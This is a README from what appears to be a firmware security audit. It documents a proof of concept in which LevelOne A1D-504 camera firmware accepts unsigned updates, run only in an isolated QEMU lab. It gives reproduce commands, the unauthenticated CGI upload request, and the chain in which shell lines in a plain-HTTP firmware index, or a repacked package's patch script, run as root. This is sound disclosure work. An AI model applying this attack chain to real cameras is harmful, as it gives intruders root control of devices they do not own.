# B15-09 PoC — LevelOne A1D-504-S1.06.18-AC: unsigned firmware update

Everything here was run on the Tsinghua server in QEMU against the extracted vendor firmware. No real
device and no live server was contacted.

## Files

| Path | Purpose |
|---|---|
| `build_poc.py` | Builds the PoC inputs from the vendor `.upg` (read only): `A1D-504-S1.06.18-AC-pwned.upg` (vendor package, only `fw_upg_patch/fw_upg_patch.sh` changed), `evil_auto.upg` (663-byte attacker package), `evil_index.txt` (HTTP "firmware index" with shell lines), `package_diff.txt` (per-member SHA-256 vendor vs PoC) |
| `emu/build_initramfs.py` | UBIFS rootfs -> newc initramfs with the original modes; adds `/lab` helpers, kernel modules, `/etc/hosts`, and replaces the NAND tools in the copy by recording stubs |
| `emu/run_vm_poc.py` | Boots one VM, probes the HTTP entry points, runs PoC 1 (online upgrade chain) and PoC 2 (unauthenticated HTTP upload); writes console, HTTP and server logs |
| `emu/guest/`, `emu/stub/` | Lab files copied into `/lab` and over the vendor NAND tools (none is vendor code) |
| `emu/evidence.py` | Composes the two verbatim excerpts that the README screenshots were rendered from |
| `emu/logs/` | Final run (`run7`, 2026-12-29 01:28 CST): `console.log`, `run.log`, `http_server.log`, `http_probes.txt`, HTTP responses, `qemu.cmd`, excerpts, PoC inputs |

## Reproduce

```sh
FW=~/FirmwareUpdateAudit/downloads/batch_15/levelone/A1D-504-S1.06.18-AC.upg
W=$(mktemp -d); export PATH=$HOME/.local/go/bin:$HOME/.conda/envs/iotverify/bin:$PATH
gzip -dc "$FW" > $W/payload.tar && tar -xf $W/payload.tar -C $W          # 7 members
ubireader_extract_files -o $W/unpacked $W/rootfs_hi3516a_2k_128k_64M.img  # UBIFS -> $W/unpacked/668653237/ubifs
python3 -I poc/build_poc.py "$FW" $W/poc
python3 -I poc/emu/build_initramfs.py $W/rootfs_hi3516a_2k_128k_64M.img \
    $W/unpacked/668653237/ubifs ~/datasets/kernels/arm_virt poc/emu $W/poc.cpio.gz
unshare -Urn sh -c 'ip link set lo up; exec python3 -I poc/emu/run_vm_poc.py '"$W"'/poc '"$W"'/out '"$W"'/poc.cpio.gz'
```

`run_vm_poc.py` refuses to start outside a route-less network namespace: the guest's only reachable
peer is the stand-in HTTP server on the namespace's `127.0.0.1:80` (seen by the guest as
`download.acti.com` → `10.0.2.2`). The VM ends by itself when the camera reboots after the upload.

## What the run shows

1. `GET /cgi-bin/update?USER=admin&PWD=&CHECK_NEW_FIRMWARE` → `401` (also with Digest / Basic
   `admin` + empty password), so the two commands `aistreamer` issues for it are run directly:
   `/etc/init.d/auto_check_new_fw "$FW_INDEX_URL" 0` and `/etc/init.d/fw_auto_upgrade ENCODER`.
   The vendor `wget` fetches the index from the stand-in server, line 38 of the script sources it
   (`[PAYLOAD-B15-09] shell lines inside the index fetched over plain HTTP executed: uid=0`), the
   attacker image is flashed (`[STUB nandwrite] dev=/dev/mtd3 …`, `/dev/mtd5 …`) and its
   `fw_upg_patch.sh` runs as root.
2. `POST /cgi-bin/cmd/update?FIRMWARE_SAVE` with the re-packed vendor package and no credentials →
   `HTTP/1.1 200 OK`; `aistreamer` runs `/etc/init.d/firmware save 1 /var/www/images/tmp/u<pid> 0`,
   the unchanged vendor kernel and rootfs members are streamed into `nandwrite` (SHA-256 equal to
   the vendor members) and the attacker lines in `fw_upg_patch.sh` run with `uid=0`.

## Notes

- Substitutions in the lab image: `bin/nandwrite`, `usr/sbin/nandwrite`, `usr/sbin/flash_eraseall`
  are stubs (no NAND on the QEMU virt board); `/etc/hosts` + `/etc/nsswitch.conf` redirect the vendor
  download host name; `/lab/*` are helper scripts. `aistreamer`, the updater scripts and BusyBox are
  the vendor's unmodified files.
- The stand-in server sends status line, headers and body in one `write`: the vendor BusyBox `wget`
  of this firmware stalls at 0 % when the body arrives in a second TCP segment.
- An earlier attempt with `restrict=on` + QEMU `guestfwd` showed the same stall; the network
  namespace approach was used for the recorded runs.
